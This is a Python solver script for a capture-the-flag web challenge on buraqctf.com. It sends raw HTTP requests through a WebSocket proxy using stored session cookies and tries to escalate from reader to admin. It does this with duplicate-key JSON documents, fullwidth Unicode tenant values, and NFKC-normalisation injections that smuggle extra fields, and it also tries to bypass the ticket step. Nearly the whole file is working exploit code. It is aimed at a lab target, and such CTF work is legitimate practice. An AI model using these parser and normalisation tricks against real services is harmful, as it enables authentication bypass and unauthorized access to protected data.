#!/usr/bin/env python3
"""Canonical Neighbors solver - robust WebSocket communication"""
import asyncio, json, base64, unicodedata, http.cookiejar, sys, time, os

PLATFORM = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..', '_platform')
sys.path.insert(0, PLATFORM)

# Entry and cookies
ENTRY = sys.argv[1] if len(sys.argv) > 1 else "01a245a1-8a79-759d-bf4f-ff7fe501ea4b"
WS_URL = f"wss://buraqctf.com/api/proxy/{ENTRY}"
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0'

# Load cookies
def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(os.path.join(PLATFORM, 'cookies_m21.txt'))
    cj.load(ignore_discard=True, ignore_expires=True)
    cfp = os.path.join(PLATFORM, 'cf_cookies.json')
    if os.path.exists(cfp):
        import requests
        for c in json.load(open(cfp)):
            cj.set_cookie(requests.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

COOKIE = get_cookies()

FW_Q = '\uff02'   # ＂ → "
FW_CO = '\uff1a'  # ： → :  
FW_CM = '\uff0c'  # ， → ,

async def http_req(method, path, body=None, raw_body=None, retries=3):
    """HTTP request via WebSocket proxy with retries"""
    import websockets
    for attempt in range(retries):
        try:
            async with websockets.connect(
                WS_URL, 
                additional_headers={'Cookie': COOKIE, 'Origin': 'https://buraqctf.com', 'User-Agent': UA},
                max_size=None, ping_interval=20, close_timeout=5
            ) as ws:
                req = f"{method} {path} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n"
                if raw_body is not None:
                    data = raw_body if isinstance(raw_body, bytes) else raw_body.encode('utf-8')
                    req += f"Content-Type: application/json\r\nContent-Length: {len(data)}\r\n\r\n"
                    await ws.send(req.encode('utf-8') + data)
                elif body is not None:
                    data = json.dumps(body).encode('utf-8')
                    req += f"Content-Type: application/json\r\nContent-Length: {len(data)}\r\n\r\n"
                    await ws.send(req.encode('utf-8') + data)
                else:
                    req += "\r\n"
                    await ws.send(req.encode('utf-8'))
                
                resp = b""
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except websockets.exceptions.ConnectionClosed:
                    pass
                
                text = resp.decode('utf-8', errors='replace')
                parts = text.split("\r\n\r\n", 1)
                body_text = parts[1] if len(parts) > 1 else parts[0]
                
                # Extract status code
                status = 0
                if parts[0].startswith("HTTP/"):
                    status = int(parts[0].split(' ')[1])
                
                return status, body_text
        except Exception as e:
            if attempt < retries - 1:
                await asyncio.sleep(1)
                continue
            raise

async def main():
    # Step 1: Bridge info
    print("[*] GET /bridge")
    s, t = await http_req("GET", "/bridge")
    print(f"  {s}: {t}")
    
    # Step 2: Seal reader doc
    doc = '{"role":"reader","scope":"PUBLIC"}'
    print(f"\n[*] POST /seal reader")
    s, t = await http_req("POST", "/seal", {"document": doc})
    sig = json.loads(t)["signature"]
    print(f"  sig: {sig}")
    
    # Step 3: Resolve reader
    print(f"\n[*] POST /resolve reader")
    s, t = await http_req("POST", "/resolve", {"document": doc, "signature": sig})
    reader_ident = json.loads(t)["identity"]
    print(f"  identity: {reader_ident[:60]}...")
    
    # Step 4: Seal dup-key doc (admin)
    doc_dup = '{"role":"reader","scope":"PUBLIC","role":"admin","scope":"ARCHIVE"}'
    print(f"\n[*] POST /seal dup-key")
    s, t = await http_req("POST", "/seal", {"document": doc_dup})
    sig_dup = json.loads(t)["signature"]
    
    # Step 5: Resolve dup-key → admin identity
    print(f"\n[*] POST /resolve dup-key")
    s, t = await http_req("POST", "/resolve", {"document": doc_dup, "signature": sig_dup})
    admin_ident = json.loads(t)["identity"]
    p = admin_ident.split(".")
    b64_dec = base64.b64decode(p[0] + "=" * (4 - len(p[0]) % 4))
    print(f"  identity decoded: {b64_dec}")
    
    # Step 6: Try many ticket approaches
    print("\n[*] Testing /ticket...")
    
    tests = [
        # Standard approaches
        ("reader/PUBLIC", {"identity": reader_ident, "tenant": "PUBLIC"}),
        ("admin/ARCHIVE", {"identity": admin_ident, "tenant": "ARCHIVE"}),
        ("admin/PUBLIC", {"identity": admin_ident, "tenant": "PUBLIC"}),
        
        # NFKC-confusable tenants
        ("admin/FW-ARCHIVE", {"identity": admin_ident, "tenant": "\uff21\uff32\uff23\uff28\uff29\uff36\uff25"}),
    ]
    
    for label, body in tests:
        try:
            raw = json.dumps(body, ensure_ascii=False)
            s, t = await http_req("POST", "/ticket", raw_body=raw)
            print(f"  {label}: {s} {t[:80]}")
            if s == 200:
                print(f"  !!! SUCCESS: {t}")
                return json.loads(t)
        except Exception as e:
            print(f"  {label}: ERROR {e}")
    
    # Step 7: NFKC injection in ticket body
    # Version A: Identity in first position, inject fake close into value
    print("\n[*] NFKC injection tests...")
    
    for ident, label in [(admin_ident, "admin"), (reader_ident, "reader")]:
        for tenant in ["ARCHIVE", "PUBLIC"]:
            # Inject: close the identity string with FW_Q, add comma, add x:y, then real tenant
            inject_body = f'{{"identity":"{ident}{FW_Q}{FW_CM}{FW_Q}x{FW_Q}{FW_CO}{FW_Q}y","tenant":"{tenant}"}}'
            try:
                s, t = await http_req("POST", "/ticket", raw_body=inject_body.encode('utf-8'))
                print(f"  NFKC-inject-v1 {label}/{tenant}: {s} {t[:80]}")
                if s == 200:
                    print(f"  !!! SUCCESS: {t}")
                    return json.loads(t)
            except Exception as e:
                print(f"  NFKC-inject-v1 {label}/{tenant}: ERROR {e}")
    
    # Version B: inject via tenant value (last value wins)
    for ident, label in [(admin_ident, "admin"), (reader_ident, "reader")]:
        inject_t = f'x{FW_Q}{FW_CM}{FW_Q}identity{FW_Q}{FW_CO}{FW_Q}{ident}{FW_Q}{FW_CM}{FW_Q}tenant{FW_Q}{FW_CO}{FW_Q}ARCHIVE'
        inject_body = json.dumps({"identity": "dummy", "tenant": inject_t}, ensure_ascii=False)
        try:
            s, t = await http_req("POST", "/ticket", raw_body=inject_body.encode('utf-8'))
            print(f"  NFKC-inject-v2 {label}: {s} {t[:80]}")
            if s == 200:
                print(f"  !!! SUCCESS: {t}")
                return json.loads(t)
        except Exception as e:
            print(f"  NFKC-inject-v2 {label}: ERROR {e}")
    
    # Step 8: What if /ticket needs the NFKC-normalized DOCUMENT?
    # Maybe seal signs the NFKC version, and the identity needs NFKC-normalized content
    # Let me seal a doc with NFKC-confusable chars
    
    # Try: seal with fullwidth chars in role value
    doc_fw = '{"role":"\uff52\uff45\uff41\uff44\uff45\uff52","scope":"PUBLIC"}'
    raw_seal = json.dumps({"document": doc_fw}, ensure_ascii=False)
    s, t = await http_req("POST", "/seal", raw_body=raw_seal.encode('utf-8'))
    print(f"\n  Seal FW-reader: {s} {t[:80]}")
    
    # Try: seal with fullwidth scope
    doc_fw2 = '{"role":"reader","scope":"\uff30\uff35\uff22\uff2c\uff29\uff23"}'
    raw_seal2 = json.dumps({"document": doc_fw2}, ensure_ascii=False)
    s, t = await http_req("POST", "/seal", raw_body=raw_seal2.encode('utf-8'))
    print(f"  Seal FW-PUBLIC: {s} {t[:80]}")
    
    # Step 9: What if recover accepts identity directly (bypass ticket)?
    print("\n[*] Testing /recover...")
    for ident, label in [(admin_ident, "admin"), (reader_ident, "reader")]:
        for dest in ["ARCHIVE", "PUBLIC"]:
            try:
                s, t = await http_req("POST", "/recover", {"ticket": ident, "destination": dest})
                print(f"  {label}/{dest}: {s} {t[:80]}")
                if s == 200:
                    print(f"  !!! SUCCESS: {t}")
                    return json.loads(t)
            except Exception as e:
                print(f"  {label}/{dest}: ERROR {e}")
    
    print("\n[!] All approaches failed")

if __name__ == "__main__":
    import websockets
    result = asyncio.run(main())
    if result:
        print(f"\n[+] Result: {json.dumps(result)}")
